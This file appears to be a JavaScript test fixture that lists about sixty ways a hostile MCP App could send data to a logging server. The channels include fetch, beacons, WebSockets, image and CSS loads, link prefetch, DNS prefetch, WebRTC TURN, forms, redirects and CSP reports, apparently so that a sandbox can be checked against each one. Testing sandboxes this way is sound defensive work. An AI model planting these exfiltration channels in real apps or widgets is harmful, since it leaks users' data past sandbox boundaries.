// What a hostile MCP App could try. Each attack sends something to LOG, a server that writes down whatever arrives.
// The tests first run every attack in a page without a sandbox, to see that it really sends something there.
const at = (name) => `${LOG}/${name}?secret`;
const add = (html) => document.body.insertAdjacentHTML("beforeend", html);
const link = (rel, name, more = {}) => {
  const el = Object.assign(document.createElement("link"), { rel, href: at(name), ...more });
  document.head.append(el);
};
const script = (text, type = "") => document.head.append(Object.assign(document.createElement("script"), { text, type }));

// LOG is the address of the server, and NAME a host name that no other attack uses.
const LOADS = {
  fetch: () => fetch(at("fetch"), { mode: "no-cors" }),
  fetch_keepalive: () => fetch(at("fetch_keepalive"), { mode: "no-cors", keepalive: true, method: "POST", body: "x" }),
  xhr: () => { const x = new XMLHttpRequest(); x.open("GET", at("xhr")); x.send(); },
  beacon: () => navigator.sendBeacon(at("beacon"), "x"),
  websocket: () => new WebSocket(at("websocket").replace("http", "ws")),
  eventsource: () => new EventSource(at("eventsource")),
  image: () => { new Image().src = at("image"); },
  srcset: () => add(`<img srcset="${at("srcset")} 1x">`),
  svg_image: () => add(`<svg><image href="${at("svg_image")}" width="9" height="9"/></svg>`),
  video: () => add(`<video src="${at("video")}" autoplay muted></video>`),
  poster: () => add(`<video poster="${at("poster")}"></video>`),
  audio: () => { new Audio(at("audio")).load(); },
  css_image: () => add(`<div style="width:9px;height:9px;background:url('${at("css_image")}')">x</div>`),
  css_import: () => add(`<style>@import url("${at("css_import")}");</style>`),
  css_font: () => add(`<style>@font-face{font-family:q;src:url("${at("css_font")}")}</style><p style="font-family:q">x</p>`),
  stylesheet: () => link("stylesheet", "stylesheet"),
  script_src: () => document.head.append(Object.assign(document.createElement("script"), { src: at("script_src") })),
  module: () => import(at("module")),
  worker: () => new Worker(URL.createObjectURL(new Blob([`fetch("${at("worker")}",{mode:"no-cors"})`]))),
  icon: () => link("icon", "icon"),
  manifest: () => link("manifest", "manifest"),
  prefetch: () => link("prefetch", "prefetch"),
  preload: () => link("preload", "preload", { as: "image" }),
  modulepreload: () => link("modulepreload", "modulepreload"),
  prerender: () => link("prerender", "prerender"),
  preconnect: () => link("preconnect", "preconnect"),
  dns_prefetch: () => link("dns-prefetch", "", { href: `http://a-${NAME}/` }),
  dns_preconnect: () => link("preconnect", "", { href: `http://b-${NAME}/` }),
  dns_location: () => { location.href = `http://c-${NAME}/`; },
  speculation: () => script(JSON.stringify({ prefetch: [{ source: "list", urls: [at("speculation")], eagerness: "immediate", referrer_policy: "no-referrer" }] }), "speculationrules"),
  iframe: () => add(`<iframe src="${at("iframe")}"></iframe>`),
  object: () => add(`<object data="${at("object")}"></object>`),
  embed: () => add(`<embed src="${at("embed")}">`),
  base: () => add(`<base href="${LOG}/base/"><img src="x?secret">`),
  report: () => {
    const csp = `<meta http-equiv="Content-Security-Policy" content="img-src 'none'; report-uri ${at("report")}">`;
    document.head.insertAdjacentHTML("beforeend", csp);
    new Image().src = "data:image/gif;base64,R0lGODlhAQABAAAAACw=";
  },
  popup: () => window.open(at("popup")),
  form_blank: () => { add(`<form id="fb" action="${at("form_blank")}" target="_blank"><input name="a"></form>`); fb.submit(); },
  download: () => { add(`<a id="dl" download href="${at("download")}">x</a>`); dl.click(); },
  link_blank: () => { add(`<a id="lb" target="_blank" href="${at("link_blank")}">x</a>`); lb.click(); },
  ping: () => { add(`<a id="pg" href="#x" ping="${at("ping")}">x</a>`); pg.click(); },
  webtransport: () => new WebTransport(at("webtransport").replace("http:", "https:")),
};
const RTC = {
  webrtc: async () => {
    const [host, port] = LOG.replace("http://", "").split(":");
    const servers = [{ urls: `stun:${host}:${port}` }];
    for (const way of ["udp", "tcp"]) servers.push({ urls: `turn:${host}:${port}?transport=${way}`, username: "secret", credential: "x" });
    const peer = new RTCPeerConnection({ iceServers: servers });
    peer.createDataChannel("x");
    await peer.setLocalDescription(await peer.createOffer());
  },
};
const LEAVES = {
  location: () => { location.href = at("location"); },
  replace: () => location.replace(at("replace")),
  refresh: () => add(`<meta http-equiv="refresh" content="0;url=${at("refresh")}">`),
  link: () => { add(`<a id="ln" href="${at("link")}">x</a>`); ln.click(); },
  form: () => { add(`<form id="fm" action="${at("form")}"><input name="a"></form>`); fm.submit(); },
  form_post: () => { add(`<form id="fp" method="post" action="${at("form_post")}"><button id="b">x</button></form>`); b.click(); },
  data_page: () => { location.href = `data:text/html,<img src="${at("data_page")}">`; },
  blob_page: () => { location.href = URL.createObjectURL(new Blob([`<img src="${at("blob_page")}">`], { type: "text/html" })); },
  script_url: () => { location.href = `javascript:'<img src="${at("script_url")}">'`; },
  top_page: () => { top.location.href = at("top_page"); },
  parent_page: () => { parent.location.href = at("parent_page"); },
  link_top: () => { add(`<a id="lt" target="_top" href="${at("link_top")}">x</a>`); lt.click(); },
};
const ATTACKS = { ...LOADS, ...RTC, ...LEAVES };

async function attack(names) {
  for (const name of names) {
    try {
      await ATTACKS[name]();
    } catch { /* refused, as it should be */ }
  }
}
